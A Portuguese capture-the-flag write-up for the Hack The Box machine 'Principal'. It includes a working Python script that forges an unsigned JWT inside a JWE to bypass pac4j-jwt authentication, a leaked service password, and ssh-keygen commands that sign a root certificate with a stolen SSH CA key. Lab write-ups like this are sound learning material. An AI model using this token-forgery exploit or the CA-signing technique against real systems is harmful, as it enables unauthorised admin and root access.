# Principal — Hack The Box

- **Plataforma:** Hack The Box
- **Objetivo:** Obter acesso inicial, escalar privilégios até `root` e capturar as flags.
- **Data:** 06/09/2026 *(extraída do log do Nmap)*

---

## 1. Reconhecimento e Varredura

Primeiro executei o `nmap` para identificar as portas abertas:

```bash
nmap -T5 10.129.102.179
```

```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-09-06 13:40 -0400
Nmap scan report for 10.129.102.179
Host is up (0.18s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE
22/tcp   open  ssh
8080/tcp open  http-proxy
```

## 2. Enumeração Web

Acessando a porta `8080`, rodei o *crawler* do Burp Suite para mapear rotas e arquivos estáticos.

> _[Nota: capturas de tela originais do Notion removidas neste export.]_

Ao inspecionar `/static/js/app.js` e os cabeçalhos HTTP de resposta, identifiquei que a aplicação utilizava `pac4j-jwt/6.0.3` e documentava o fluxo de autenticação:

```javascript
/**
 * Principal Internal Platform - Client Application
 * Version: 1.2.0
 *
 * Authentication flow:
 * 1. User submits credentials to /api/auth/login
 * 2. Server returns encrypted JWT (JWE) token
 * 3. Token is stored and sent as Bearer token for subsequent requests
 *
 * Token handling:
 * - Tokens are JWE-encrypted using RSA-OAEP-256 + A128GCM
 * - Public key available at /api/auth/jwks for token verification
 * - Inner JWT is signed with RS256
 *
 * JWT claims schema:
 *   sub   - username
 *   role  - one of: ROLE_ADMIN, ROLE_MANAGER, ROLE_USER
 *   iss   - "principal-platform"
 *   iat   - issued at (epoch)
 *   exp   - expiration (epoch)
 */
```

## 3. Exploração (Bypass de Assinatura JWE/JWT no `pac4j`)

Pesquisando vulnerabilidades conhecidas em `pac4j-jwt/6.0.3`, encontrei uma falha no processo de validação do JWT interno (*inner token*) dentro de um token JWE: quando o algoritmo do JWT interno é definido como `none`, o `pac4j` falha ao validar a assinatura e aceita o token como válido.

Como `/api/auth/jwks` expunha a chave pública RSA e o arquivo `app.js` fornecia o esquema das *claims*, criei um script em Python para forjar um JWT com `alg: "none"` e `role: "ROLE_ADMIN"`, encapsulando-o em um JWE válido:

```python
import time, json, base64, os
from cryptography.hazmat.primitives.asymmetric import padding
from cryptography.hazmat.primitives.asymmetric.rsa import RSAPublicNumbers
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from cryptography.hazmat.primitives import hashes
from cryptography.hazmat.backends import default_backend

def b64u(data): return base64.urlsafe_b64encode(data).rstrip(b'=').decode()
def b64ud(s):   return base64.urlsafe_b64decode(s + '=' * (-len(s) % 4))

def jwt_to_jwe(plain_jwt, n_b64, e_b64, kid="enc-key-1"):
    pub = RSAPublicNumbers(
        int.from_bytes(b64ud(e_b64), 'big'),
        int.from_bytes(b64ud(n_b64), 'big')
    ).public_key(default_backend())
    cek, iv = os.urandom(16), os.urandom(12)
    enc_key = pub.encrypt(cek, padding.OAEP(padding.MGF1(hashes.SHA256()), hashes.SHA256(), None))
    protected = b64u(json.dumps({"alg": "RSA-OAEP-256", "enc": "A128GCM", "kid": kid, "cty": "JWT"}, separators=(',', ':')).encode())
    ct = AESGCM(cek).encrypt(iv, plain_jwt.encode(), protected.encode())
    return ".".join([protected, b64u(enc_key), b64u(iv), b64u(ct[:-16]), b64u(ct[-16:])])

N = "<PUBLIC_KEY_MODULUS_FROM_JWKS>"

h = b64u(json.dumps({"alg": "none", "typ": "JWT"}, separators=(',', ':')).encode())
p = b64u(json.dumps({
    "sub": "admin",
    "role": "ROLE_ADMIN",
    "iss": "principal-platform",
    "iat": int(time.time()),
    "exp": int(time.time()) + 3600
}, separators=(',', ':')).encode())
plain_jwt = f"{h}.{p}."

print(jwt_to_jwe(plain_jwt, N, "AQAB"))
```

Com o token forjado, consultei os endpoints protegidos:

```bash
curl -i -H "Authorization: Bearer $(python3 jwt2jwe.py)" http://10.129.102.87:8080/api/users
```

E também `/api/settings`, obtendo a lista de usuários (`admin`, `svc-deploy`, `jthompson`, `amorales`, `bwright`, `kkumar`, `mwilson`, `lzhang`) e a senha `D3pl0y_$$H_Now42!`.

Testando essas credenciais no SSH via `nxc`, obtive acesso como `svc-deploy` e capturei a flag de usuário em `/home/svc-deploy/flag`:

- **Flag de usuário:** `<FLAG_REDACTED>`

## 4. Escalação de Privilégios (Assinatura de Certificado SSH)

Procurando diretórios graváveis/legíveis pelo grupo `deployers`, encontrei `/opt/principal/ssh`:

```text
drwxr-x--- 2 root deployers 4096 Mar 11 04:22 .
drwxr-xr-x 5 root root      4096 Mar 11 04:22 ..
-rw-r----- 1 root deployers  288 Mar  5 21:05 README.txt
-rw-r----- 1 root deployers 3381 Mar  5 21:05 ca
-rw-r--r-- 1 root root       742 Mar  5 21:05 ca.pub
```

Os arquivos `ca` e `ca.pub` eram a chave da autoridade certificadora (CA) SSH confiável pela máquina.

> **Segurança:** o conteúdo da chave privada `ca` foi omitido deste writeup.

Copiei a chave `ca` para minha máquina, gerei um novo par de chaves RSA e assinei um certificado para o usuário `root`:

```bash
ssh-keygen -t rsa -b 4096 -f /tmp/fake_root -N ""
ssh-keygen -s ca -I "pwned" -n root -V +1h /tmp/fake_root.pub
ssh-keygen -L -f /tmp/fake_root-cert.pub
```

Conectei ao servidor como `root` utilizando o certificado forjado:

```bash
ssh -i /tmp/fake_root -o CertificateFile=/tmp/fake_root-cert.pub root@10.129.102.87
```

- **Flag de root (`/root/flag.txt`):** `<FLAG_REDACTED>`
